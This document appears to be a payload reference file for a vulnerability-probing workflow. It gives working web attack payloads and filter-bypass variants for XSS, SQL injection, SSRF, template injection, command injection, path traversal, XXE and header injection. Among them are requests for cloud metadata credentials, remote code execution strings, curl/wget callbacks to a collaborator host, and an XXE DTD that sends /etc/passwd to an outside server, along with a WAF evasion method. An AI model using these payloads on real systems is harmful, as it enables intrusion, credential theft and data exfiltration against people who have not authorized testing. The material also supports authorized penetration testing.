# Payload Templates Reference

> **Usage rule:** These are *starting point* payloads. Phase 5 of the vuln-probe workflow
> requires you to adapt and evolve these based on actual server responses. Never dump
> this entire file as a payload list — select the section relevant to the classified vector
> and observed context, then derive new payloads from responses.

## Table of Contents
1. [XSS — by reflection context](#xss)
2. [SQL Injection — by DB and technique](#sqli)
3. [SSRF — by filter bypass type](#ssrf)
4. [SSTI — by template engine](#ssti)
5. [Command Injection — by OS and context](#cmdi)
6. [Path Traversal — by encoding](#lfi)
7. [XXE — by delivery type](#xxe)
8. [CRLF / Header Injection](#crlf)
9. [Adaptive Refinement Patterns](#adaptive)

---

## 1. XSS Payload Templates {#xss}

### Context: HTML Body (between tags)
```
Initial probe set (4 payloads):
<vuln0probe1>                        ← tag injection canary (harmless)
<script>alert(1)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
```

**If `<script>` is filtered (observe stripped vs encoded):**
```
<img src=x onerror=alert(document.domain)>
<details open ontoggle=alert(1)>
<video src=1 onerror=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
```

**If ALL tags are HTML-encoded in response:**
→ Re-classify. This context is likely not injectable for XSS.
→ Check if there is a *separate* JS context where this value is also used.

### Context: HTML Attribute (inside a tag, not event handler)
```
Observed: <input value="FUZZ">

Initial probe set:
"                                    ← attribute breakout canary
" autofocus onfocus="alert(1)
"><img src=x onerror=alert(1)>
" onmouseover="alert(1)" x="
```

**If `"` is encoded but `'` is not:**
```
' onmouseover='alert(1)
' onfocus='alert(1)' autofocus='
```

**If attribute is unquoted (e.g., `<input value=FUZZ>`):**
```
x onmouseover=alert(1)
x/onclick=alert(1)
```

### Context: JavaScript String Variable
```
Observed: var x = "FUZZ"; or var x = 'FUZZ';

Initial probe set:
"                                    ← string breakout canary
";alert(1)//
"-alert(1)-"
\";alert(1)//
```

**If backslash escaping is applied (`"` → `\"`):**
→ Try Unicode escaping: `\u0022` or `\x22`
→ Try breaking out of the JS context via closing `</script>` tag

### Context: href / src Attribute
```
Observed: <a href="FUZZ"> or <img src="FUZZ">

javascript:alert(document.domain)
javascript:void(alert(1))
data:text/html,<script>alert(1)</script>
```

**If `javascript:` is filtered:**
```
JaVaScRiPt:alert(1)
java&#x09;script:alert(1)          ← tab encoded
java%09script:alert(1)
&#106;avascript:alert(1)
```

---

## 2. SQL Injection Templates {#sqli}

### Numeric Parameter (no quotes needed)
```
Baseline: id=5

Initial probe set:
5'                                   ← syntax error canary
5 AND 1=1                            ← boolean true
5 AND 1=2                            ← boolean false (different content = confirmed)
5 AND SLEEP(3)--                     ← time-based (MySQL)
5 ORDER BY 100--                     ← column count (error = fewer columns)
```

### String Parameter (quoted)
```
Baseline: name=admin

Initial probe set:
admin'                               ← syntax error canary
admin' AND '1'='1                    ← boolean true
admin' AND '1'='2                    ← boolean false
admin' AND SLEEP(3)--                ← time-based
admin'--                             ← comment-out remainder
```

### Union-Based (after column count confirmed)
```
Confirmed 3 columns via ORDER BY:

5 UNION SELECT NULL,NULL,NULL--
5 UNION SELECT 'vuln0probe1',NULL,NULL--   ← find string column
5 UNION SELECT version(),user(),database()--
```

### Error-Based (MySQL)
```
5 AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--
5 AND UPDATEXML(1,CONCAT(0x7e,(SELECT user())),1)--
```

### Error-Based (MSSQL)
```
5; SELECT 1/0--
5 AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
```

### Time-Based Payloads by DB
```
MySQL:       5 AND SLEEP(5)--
MSSQL:       5; WAITFOR DELAY '0:0:5'--
PostgreSQL:  5; SELECT pg_sleep(5)--
Oracle:      5 AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)--
SQLite:      5 AND 1=(SELECT 1 FROM (SELECT SLEEP(5)) AS t)--
```

### If Keywords Are WAF-Blocked
```
SELECT    → SEL/**/ECT | %53ELECT | SeLeCt
UNION     → UN/**/ION | UNiOn
SLEEP     → benchmark(10000000,MD5(1)) [MySQL alt]
AND       → &&
OR        → ||
-- (comment) → # | /**/ | /*!*/
```

---

## 3. SSRF Templates {#ssrf}

### Basic Detection
```
http://[collaborator-url]/ssrf
file:///etc/passwd
http://127.0.0.1/
http://localhost/
```

### Cloud Metadata
```
AWS:    http://169.254.169.254/latest/meta-data/
        http://169.254.169.254/latest/meta-data/iam/security-credentials/
GCP:    http://metadata.google.internal/computeMetadata/v1/
Azure:  http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### IP Bypass Variants (when 127.0.0.1 is blocked)
```
http://127.1
http://127.0.1
http://0x7f000001
http://2130706433
http://0177.0.0.1           ← octal
http://localhost
http://[::1]
http://[0:0:0:0:0:ffff:127.0.0.1]
http://spoofed.burpcollaborator.net  ← DNS rebinding
```

### Protocol Confusion
```
file:///etc/passwd
dict://127.0.0.1:6379/info       ← Redis ping
gopher://127.0.0.1:6379/_*1%0d%0a$8%0d%0aflushall%0d%0a
ftp://127.0.0.1:21/
```

### Adaptive: If http:// scheme is blocked
```
HTTPS://127.0.0.1/
HtTp://127.0.0.1/
http://@127.0.0.1/
http://foo@127.0.0.1/
http://127.0.0.1#@expected-host.com/
```

---

## 4. SSTI Templates {#ssti}

### Detection (engine-agnostic)
```
{{7*7}}
${7*7}
<%= 7*7 %>
#{7*7}
*{7*7}
```

### Jinja2 (Python)
```
Initial: {{7*7}}  →  49 confirmed

{{config}}
{{self.__class__.__mro__[1].__subclasses__()}}
{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}
```

### Twig (PHP)
```
{{7*'7'}}  →  '49' (string multiply)
{{dump(app)}}
{{app.request.server.all|join(',')}}
```

### Freemarker (Java)
```
${7*7}
${"freemarker.template.utility.Execute"?new()("id")}
```

### Velocity (Java)
```
#set($x = 7*7)$x
#set($e="e")${e.class.forName("java.lang.Runtime").getMethod("exec","".class).invoke(e.class.forName("java.lang.Runtime").getMethod("getRuntime").invoke(null),"id")}
```

---

## 5. Command Injection Templates {#cmdi}

### Detection Canaries (Time-Based)
```
Linux:   ; sleep 5
         | sleep 5
         ` sleep 5 `
         $(sleep 5)
         %0asleep 5

Windows: & timeout /t 5 /nobreak
         | timeout /t 5 /nobreak
         && ping -n 5 127.0.0.1
```

### OOB Detection
```
; curl http://[collaborator]/cmdi
; wget http://[collaborator]/cmdi
; nslookup [collaborator]
; ping -c 1 [collaborator]
```

### If Spaces Are Filtered
```
${IFS}          → replaces space in bash
{cat,/etc/passwd}
$'\x20'         → hex space
%09             → tab as space
```

### If Common Commands Are Filtered
```
/usr/bin/id     → full path
w\ho\ami        → backslash break
wh"o"ami        → quote insertion
$(printf '\167\150\157\141\155\151')  → octal id command
```

---

## 6. Path Traversal Templates {#lfi}

### Basic Traversal
```
../etc/passwd
../../etc/passwd
../../../etc/passwd
../../../../../../../../etc/passwd
```

### Encoding Variants (when `../` is filtered)
```
..%2Fetc%2Fpasswd
%2e%2e%2fetc%2fpasswd
%2e%2e%5cetc%5cpasswd      ← Windows
....//....//etc/passwd      ← double-dot bypass
..%252fetc%252fpasswd       ← double URL encode
..%c0%afetc%c0%afpasswd     ← invalid UTF-8 overlong
..%ef%bc%8fetc%ef%bc%8fpasswd ← Unicode fullwidth /
```

### PHP Wrappers (when direct traversal is blocked)
```
php://filter/convert.base64-encode/resource=index.php
php://filter/read=string.rot13/resource=config.php
php://input                 → POST body as file
data://text/plain;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==
```

### Null Byte (legacy PHP <5.3)
```
../../../../etc/passwd%00.jpg
../../../../etc/passwd%00
```

### Windows Specific
```
..\..\..\windows\win.ini
..\..\..\..\boot.ini
C:\windows\win.ini
```

---

## 7. XXE Templates {#xxe}

### Basic Entity Detection
```xml
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY probe "vuln0probe1">]>
<root><item>&probe;</item></root>
```
If `vuln0probe1` appears in response → XXE confirmed.

### File Read
```xml
<?xml version="1.0"?>
<!DOCTYPE test [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

### Blind XXE (OOB via DTD)
```xml
<?xml version="1.0"?>
<!DOCTYPE test [
  <!ENTITY % remote SYSTEM "http://[collaborator]/evil.dtd">
  %remote;
]>
<root/>
```
`evil.dtd` content:
```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % exfil "<!ENTITY &#x25; send SYSTEM 'http://[collaborator]/?d=%file;'>">
%exfil;
%send;
```

### SVG XXE (file upload)
```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg width="100px" height="100px" xmlns="http://www.w3.org/2000/svg">
<text>&xxe;</text>
</svg>
```

---

## 8. CRLF / Header Injection {#crlf}

### Detection Probe
```
param=%0d%0aX-Vuln0Probe:%20injected
param=%0aX-Vuln0Probe:%20injected
param=%0d%0a%0d%0a<html>injected</html>
```
Check raw response headers for `X-Vuln0Probe`.

### Response Splitting (HTTP/1.1)
```
param=value%0d%0aContent-Length:%200%0d%0a%0d%0aHTTP/1.1%20200%20OK%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<html>injected</html>
```

### Host Header Injection
```
Host: attacker.com
Host: legitimate.com:80@attacker.com
Host: legitimate.com.attacker.com
X-Forwarded-Host: attacker.com
X-Host: attacker.com
```

---

## 9. Adaptive Refinement Patterns {#adaptive}

These patterns apply *across all vector types* when initial payloads are filtered.

### WAF Evasion Framework

**Step 1: Identify what exactly is blocked**
Send individual characters/keywords, not combined payloads:
```
Probe 1: <
Probe 2: script
Probe 3: <script
Probe 4: <script>
Probe 5: alert
Probe 6: alert(1)
```
Find the *minimum blocked unit* — this tells you what to bypass.

**Step 2: Apply encoding ladder**
```
Level 1: Raw                    <script>
Level 2: HTML entity            &lt;script&gt;
Level 3: URL encode             %3cscript%3e
Level 4: Double URL encode      %253cscript%253e
Level 5: Unicode                \u003cscript\u003e
Level 6: Mix                    %3Cscript>  (partial encode)
Level 7: Case mutation          <ScRiPt>
Level 8: Comment insertion      <scr<!---->ipt>
Level 9: Whitespace variants    <script\t>, <script\n>, <script/onerror>
```

**Step 3: Context shifting**
If the blocked payload doesn't work in one context, probe whether the same value appears in a different response context (headers, JSON, HTML attribute vs body) and adapt accordingly.

**Step 4: Alternative syntax**
For every blocked element, enumerate syntactic alternatives:
```
alert(1)      → alert`1`  | confirm(1) | prompt(1) | (1)
<script>      → <svg> | <img> | <details> | <video>
SLEEP(5)      → BENCHMARK(10000000,MD5(1))
../           → ....// | ..%2f | %2e%2e/
```

### Documenting Derived Payloads

For each adapted payload, record:
```
Source observation: [what the server did to original payload]
Hypothesis:         [what filtering rule is in place]
Derived payload:    [new payload designed to evade that rule]
Result:             [what the server does with derived payload]
Conclusion:         [confirmed bypass / filter chain identified / dead end]
```
